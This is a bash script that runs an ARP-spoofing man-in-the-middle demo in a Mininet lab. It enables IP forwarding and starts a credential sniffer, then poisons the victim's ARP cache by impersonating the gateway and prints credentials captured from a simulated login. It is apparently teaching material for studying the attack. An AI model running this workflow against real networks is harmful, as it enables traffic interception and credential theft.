#!/usr/bin/env bash
# run_demo.sh - Orchestrates the full ARP Spoofing MITM demo inside Mininet.
#
# Usage (from the repo root, inside a Mininet CLI or xterm):
#   sudo bash demo/run_demo.sh
#
# The script must be run on the ATTACKER host (h2) inside Mininet,
# or via 'h2 bash demo/run_demo.sh' from the Mininet CLI.

set -e  # Exit immediately on any error

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------
VICTIM_IP="10.0.0.1"
GATEWAY_IP="10.0.0.254"
SERVER_IP="10.0.0.3"
SERVER_PORT="8080"
ATTACKER_IFACE="h2-eth0"
ATTACK_DIR="$(cd "$(dirname "$0")/../attack" && pwd)"
SERVER_DIR="$(cd "$(dirname "$0")/../server" && pwd)"
CAPTURE_DIR="$(cd "$(dirname "$0")/../capture" && pwd)"
CREDS_OUTPUT="/tmp/sniffed_credentials.txt"

# PIDs of background processes – cleaned up in the EXIT trap
SNIFFER_PID=""
POISON_PID=""
SERVER_PID=""

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

banner() {
    echo ""
    echo "╔══════════════════════════════════════════════════════════════╗"
    printf  "║  %-60s  ║\n" "$1"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo ""
}

ok()   { echo "[✓] $*"; }
info() { echo "[*] $*"; }
warn() { echo "[!] $*"; }

cleanup() {
    banner "CLEANUP: Restoring network to clean state"

    if [[ -n "$POISON_PID" ]] && kill -0 "$POISON_PID" 2>/dev/null; then
        warn "Stopping ARP poisoner (PID $POISON_PID)…"
        kill "$POISON_PID" 2>/dev/null || true
    fi

    if [[ -n "$SNIFFER_PID" ]] && kill -0 "$SNIFFER_PID" 2>/dev/null; then
        warn "Stopping sniffer (PID $SNIFFER_PID)…"
        kill "$SNIFFER_PID" 2>/dev/null || true
    fi

    if [[ -n "$SERVER_PID" ]] && kill -0 "$SERVER_PID" 2>/dev/null; then
        warn "Stopping fake HTTP server (PID $SERVER_PID)…"
        kill "$SERVER_PID" 2>/dev/null || true
    fi

    info "Restoring ARP tables…"
    python3 "$ATTACK_DIR/restore.py" \
        --target "$VICTIM_IP" \
        --gateway "$GATEWAY_IP" \
        --interface "$ATTACKER_IFACE" 2>/dev/null || true

    info "Disabling IP forwarding…"
    python3 "$ATTACK_DIR/ip_forward.py" disable 2>/dev/null || true

    ok "Cleanup complete."
}

# Register cleanup to run whenever the script exits (normal or error)
trap cleanup EXIT

# ---------------------------------------------------------------------------
# Step 0 – Pre-flight checks
# ---------------------------------------------------------------------------

banner "STEP 0: Pre-flight checks"

if [[ $EUID -ne 0 ]]; then
    echo "[ERROR] This script must be run as root. Use: sudo bash demo/run_demo.sh"
    exit 1
fi
ok "Running as root."

if ! python3 -c "import mininet" 2>/dev/null; then
    echo "[ERROR] Mininet Python module not found. Install it first."
    exit 1
fi
ok "Mininet found."

if ! python3 -c "import scapy" 2>/dev/null; then
    echo "[ERROR] Scapy not found. Run: pip3 install scapy"
    exit 1
fi
ok "Scapy found."

# ---------------------------------------------------------------------------
# Step 1 – Show initial (clean) ARP tables
# ---------------------------------------------------------------------------

banner "STEP 1: Initial ARP tables (should be empty or clean)"
arp -n || true

# ---------------------------------------------------------------------------
# Step 2 – Start the fake HTTP server on h3
# ---------------------------------------------------------------------------

banner "STEP 2: Starting fake HTTP server on h3 ($SERVER_IP:$SERVER_PORT)"

# In a real Mininet session this runs inside h3's namespace.
# Here we start it in background; Mininet topology must already be up.
python3 "$SERVER_DIR/fake_server.py" \
    --host 0.0.0.0 \
    --port "$SERVER_PORT" &
SERVER_PID=$!
info "Fake server started (PID $SERVER_PID)"
sleep 1

# ---------------------------------------------------------------------------
# Step 3 – Enable IP forwarding
# ---------------------------------------------------------------------------

banner "STEP 3: Enabling IP forwarding on attacker"
python3 "$ATTACK_DIR/ip_forward.py" enable
python3 "$ATTACK_DIR/ip_forward.py" status

# ---------------------------------------------------------------------------
# Step 4 – Start the sniffer in background
# ---------------------------------------------------------------------------

banner "STEP 4: Starting credential sniffer on $ATTACKER_IFACE"
python3 "$CAPTURE_DIR/sniffer.py" \
    --interface "$ATTACKER_IFACE" \
    --output "$CREDS_OUTPUT" \
    --verbose &
SNIFFER_PID=$!
info "Sniffer started (PID $SNIFFER_PID)"
sleep 1

# ---------------------------------------------------------------------------
# Step 5 – Launch ARP Poisoning in background (20 rounds)
# ---------------------------------------------------------------------------

banner "STEP 5: Launching ARP Poisoning attack"
info "Attacker ($ATTACKER_IFACE) will impersonate the gateway ($GATEWAY_IP) to victim ($VICTIM_IP)"

python3 "$ATTACK_DIR/arp_poison.py" \
    --target    "$VICTIM_IP" \
    --gateway   "$GATEWAY_IP" \
    --interface "$ATTACKER_IFACE" \
    --interval  2 \
    --count     20 &
POISON_PID=$!
info "ARP Poisoner started (PID $POISON_PID)"

# ---------------------------------------------------------------------------
# Step 6 – Wait and show poisoned ARP tables
# ---------------------------------------------------------------------------

banner "STEP 6: Waiting 5 s for poison to propagate, then showing ARP tables"
sleep 5
info "ARP tables after poisoning:"
arp -n || true

# ---------------------------------------------------------------------------
# Step 7 – Simulate victim HTTP request
# ---------------------------------------------------------------------------

banner "STEP 7: Simulating victim login (curl from h1)"
info "Sending POST to http://$SERVER_IP:$SERVER_PORT/login with fake credentials…"

# In a Mininet CLI you would run: h1 curl ...
# Here we simulate with a direct curl (attacker machine sees the traffic)
curl -s -o /dev/null \
     -X POST "http://$SERVER_IP:$SERVER_PORT/login" \
     --data "username=victima%40hotel.com&password=SuperSecret123" \
     || warn "curl failed – make sure h1 can reach h3 through the attacker"

sleep 2

# ---------------------------------------------------------------------------
# Step 8 – Display captured credentials
# ---------------------------------------------------------------------------

banner "STEP 8: Captured credentials"
if [[ -f "$CREDS_OUTPUT" ]] && [[ -s "$CREDS_OUTPUT" ]]; then
    cat "$CREDS_OUTPUT"
else
    warn "No credentials file found at $CREDS_OUTPUT"
    warn "Check the sniffer output above for intercepted data."
fi

banner "DEMO COMPLETE – Cleanup will run now (trap EXIT)"
# cleanup() is called automatically via trap
